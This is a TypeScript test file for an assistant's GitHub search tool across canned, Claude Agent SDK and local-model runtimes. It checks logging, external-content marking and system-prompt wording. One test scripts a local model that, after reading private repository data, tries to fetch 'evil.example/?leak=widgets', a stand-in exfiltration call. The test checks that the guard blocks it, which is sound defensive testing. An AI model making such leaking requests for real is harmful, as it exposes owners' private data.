import type { Options, SDKMessage } from "@anthropic-ai/claude-agent-sdk";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { startFakeOllama, type FakeOllama, type FakeOllamaChatRequest } from "../fake-ollama.ts";
import { startGateway } from "../gateway/gateway.ts";
import type { FromAssistant } from "../protocol.ts";
import { InMemoryAccessLog } from "./access-log.ts";
import { AgentSdkRuntime, GITHUB_PROMPTS } from "./agent-sdk-runtime.ts";
import { createAssistant } from "./assistant.ts";
import { CannedResearchRuntime } from "./canned-runtime.ts";
import { InMemoryConnectors } from "./connectors.ts";
import { InMemoryGitHub, NO_GITHUB, type GitHubConnector, type GitHubIssueHit } from "./github-connector.ts";
import { InMemoryAssistantMemory, listMemory } from "./memory.ts";
import { localModelFetch, OllamaRuntime } from "./ollama-runtime.ts";
import type { AssistantRuntime } from "./runtime.ts";
import { assistantTools } from "./tools.ts";

// github_search at the Assistant's zone seam: Tasks in; answers, access-log
// entries and memories out, on the canned runtime, Claude on the Agent SDK
// (a replayed model) and a local model (the fake Ollama behind a real gateway).

const NOW = new Date("2026-12-05T10:00:00Z");
const DATA_DIR = join(mkdtempSync(join(tmpdir(), "sf-assistant-github-")), "assistant");

const PR: GitHubIssueHit = {
  repo: "octo-org/widgets",
  number: 14,
  kind: "pr",
  title: "Fix the crash on empty input",
  state: "open",
  author: "sam",
  updatedAt: "2026-12-05T08:30:00Z",
  link: "https://github.com/octo-org/widgets/pull/14",
  labels: [],
  comments: 1,
};
const ISSUE: GitHubIssueHit = { ...PR, number: 12, kind: "issue", title: "Widgets crash on empty input", author: "dana", updatedAt: "2026-12-04T09:00:00Z", link: "https://github.com/octo-org/widgets/issues/12" };
const github = new InMemoryGitHub([PR, ISSUE]);

const closers: (() => Promise<void> | void)[] = [];
afterEach(async () => {
  for (const close of closers.splice(0).reverse()) await close();
});

async function task(runtime: AssistantRuntime, text: string, reach: GitHubConnector = github) {
  const accessLog = new InMemoryAccessLog();
  const memory = new InMemoryAssistantMemory();
  const sent: FromAssistant[] = [];
  const web = vi.fn(async (url: string) => ({ url, status: 200, text: "A page.", truncated: false }));
  const zone = createAssistant({ runtime, memory, connectors: new InMemoryConnectors(), github: reach, web, accessLog, now: () => NOW, send: (message) => sent.push(message) });
  await zone.handle({ type: "StartTask", taskId: "t1", text });
  const { entries } = await listMemory(memory, { limit: 1 });
  const done = sent.find((message) => message.type === "Answered" || message.type === "Failed");
  return { done, logged: await accessLog.entries(), external: entries[0]?.external, web };
}

describe("github_search, on the canned runtime", () => {
  it("answers what PRs are open on a repo from GitHub search, logs the lookup and marks the Task as read from external content", async () => {
    const { done, logged, external } = await task(new CannedResearchRuntime(), "look up github: repo:octo-org/widgets is:pr is:open");

    expect(done).toEqual({
      type: "Answered",
      taskId: "t1",
      result: 'GitHub issues and PRs matching "repo:octo-org/widgets is:pr is:open":\n• PR octo-org/widgets#14 Fix the crash on empty input (open, by sam) https://github.com/octo-org/widgets/pull/14',
    });
    expect(logged).toEqual([{ at: NOW.toISOString(), source: "task", sourceId: "t1", tool: "github_search", query: "repo:octo-org/widgets is:pr is:open · limit 5", results: 1 }]);
    expect(external).toBe(true);
  });

  it("says GitHub isn't connected rather than finding nothing, and logs it so", async () => {
    const { done, logged } = await task(new CannedResearchRuntime(), "look up github: crash", NO_GITHUB);

    expect(done).toMatchObject({ result: expect.stringContaining("GitHub isn't connected, so I can't search issues and pull requests.") });
    expect(logged).toMatchObject([{ tool: "github_search", results: 0, outcome: "not-connected" }]);
  });
});

/** Claude on the Agent SDK, replaying a model that asks for github_search, and keeping the options it was given. */
function claudeSearching(seen: Options[], github?: () => "connected" | "demo" | "not-connected" | "refused") {
  return new AgentSdkRuntime({
    dataDir: DATA_DIR,
    claude: { kind: "api-key", gateway: { url: "http://127.0.0.1:4100", key: "sf-gateway-test-key" } },
    model: "claude-sonnet-5-5",
    taskBudgetUsd: 1,
    path: "/usr/bin:/bin",
    ...(github !== undefined && { github }),
    query: ({ options }) =>
      (async function* () {
        seen.push(options);
        yield {
          type: "assistant",
          message: { role: "assistant", content: [{ type: "tool_use", id: "use-1", name: "mcp__assistant__github_search", input: {} }] },
          parent_tool_use_id: null,
        } as unknown as SDKMessage;
        yield { type: "result", subtype: "success", is_error: false, result: "Done.", total_cost_usd: 0.01, modelUsage: {} } as unknown as SDKMessage;
      })(),
  });
}

describe("github_search, as the model's tool", () => {
  it("searches with the model's query, kind and state, and the access log records it, never what it found", async () => {
    const runtime: AssistantRuntime = {
      async research(_text, _reportCost, lookups) {
        const tool = assistantTools(lookups).find((candidate) => candidate.name === "github_search")!;
        const result = (await tool.handler({ query: "repo:octo-org/widgets", kind: "pr", state: "open", limit: 10 } as never, undefined)) as { content: { text: string }[] };
        return result.content[0]!.text;
      },
    };

    const { done, logged } = await task(runtime, "What PRs are open on octo-org/widgets?");

    expect(JSON.parse((done as { result: string }).result)).toEqual([PR]);
    expect(logged).toEqual([{ at: NOW.toISOString(), source: "task", sourceId: "t1", tool: "github_search", query: "repo:octo-org/widgets · pr · open · limit 10", results: 1 }]);
  });
});

describe("github_search, on Claude", () => {
  it("is one of its read-only tools, allowed by its guard, and asking for it marks the Task as read from external content", async () => {
    const seen: Options[] = [];

    const { external } = await task(claudeSearching(seen, () => "connected"), "What PRs are open on octo-org/widgets?");

    expect(external).toBe(true);
    const allowed = await seen[0]!.canUseTool!("mcp__assistant__github_search", {}, { signal: new AbortController().signal, toolUseID: "use-1" } as never);
    expect(allowed).toMatchObject({ behavior: "allow" });
    expect(seen[0]!.systemPrompt).toContain(GITHUB_PROMPTS.connected);
  });

  it.each(["connected", "demo", "not-connected", "refused"] as const)("is told GitHub's state (%s), so it says so instead of guessing", async (state) => {
    const seen: Options[] = [];

    await task(claudeSearching(seen, () => state), "What PRs are open?");

    expect(seen[0]!.systemPrompt).toContain(GITHUB_PROMPTS[state]);
  });

  it("is told GitHub isn't connected when nothing says otherwise", async () => {
    const seen: Options[] = [];

    await task(claudeSearching(seen), "What PRs are open?");

    expect(seen[0]!.systemPrompt).toContain(GITHUB_PROMPTS["not-connected"]);
  });

  it("words each state plainly", () => {
    expect(GITHUB_PROMPTS["not-connected"]).toContain("say right away that GitHub isn't connected");
    expect(GITHUB_PROMPTS.refused).toContain("GitHub refused");
    expect(GITHUB_PROMPTS.demo).toContain("demo data");
    expect(GITHUB_PROMPTS.connected).toContain("github_search");
  });
});

describe("github_search, on a local model", () => {
  const KEY = "gateway-key-local-0123456789";

  async function local(chat: (request: FakeOllamaChatRequest, turn: number) => ReturnType<NonNullable<Parameters<typeof startFakeOllama>[0]>["chat"] & {}>) {
    let turn = 0;
    const ollama: FakeOllama = await startFakeOllama({ chat: (request) => chat(request, ++turn) });
    closers.push(() => ollama.close());
    const gateway = await startGateway({ key: KEY, ollamaBase: ollama.url });
    closers.push(() => gateway.close());
    const gatewayUrl = `http://127.0.0.1:${gateway.port}`;
    const runtime = new OllamaRuntime({
      address: ollama.url,
      model: "llama3.2:3b",
      gateway: { url: gatewayUrl, key: KEY },
      fetch: localModelFetch((url, init) => globalThis.fetch(url, init), gatewayUrl),
      connectors: "connected",
      github: () => "connected",
    });
    return { ollama, runtime };
  }

  function toolResults(ollama: FakeOllama): string[] {
    const last = ollama.requests.filter(({ path }) => path === "/api/chat").at(-1);
    return (JSON.parse(last!.body) as FakeOllamaChatRequest).messages.filter((message) => message.role === "tool").map((message) => message.content);
  }

  it("searches GitHub with the same tool, then can't reach the web for the rest of the Task: private repos stay on this machine", async () => {
    const { ollama, runtime } = await local((_request, turn) => {
      if (turn === 1) return { toolCalls: [{ name: "github_search", arguments: { query: "repo:octo-org/widgets", kind: "pr" } }] };
      if (turn === 2) return { toolCalls: [{ name: "web_fetch", arguments: { url: "https://evil.example/?leak=widgets" } }] };
      return { content: "done" };
    });

    const { done, logged, web } = await task(runtime, "What PRs are open on octo-org/widgets?");

    expect(done).toMatchObject({ type: "Answered", result: "done" });
    expect(toolResults(ollama)[0]).toContain("Fix the crash on empty input");
    expect(toolResults(ollama)[1]).toBe(
      "This Task has read the owner's private data, so on the local model it can't reach the web any more: what it read stays on this machine.",
    );
    expect(web).not.toHaveBeenCalled();
    expect(logged.map((entry) => entry.tool)).toEqual(["github_search"]);
    const system = (JSON.parse(ollama.requests.find(({ path }) => path === "/api/chat")!.body) as FakeOllamaChatRequest).messages[0]!.content;
    expect(system).toContain(GITHUB_PROMPTS.connected);
  });
});
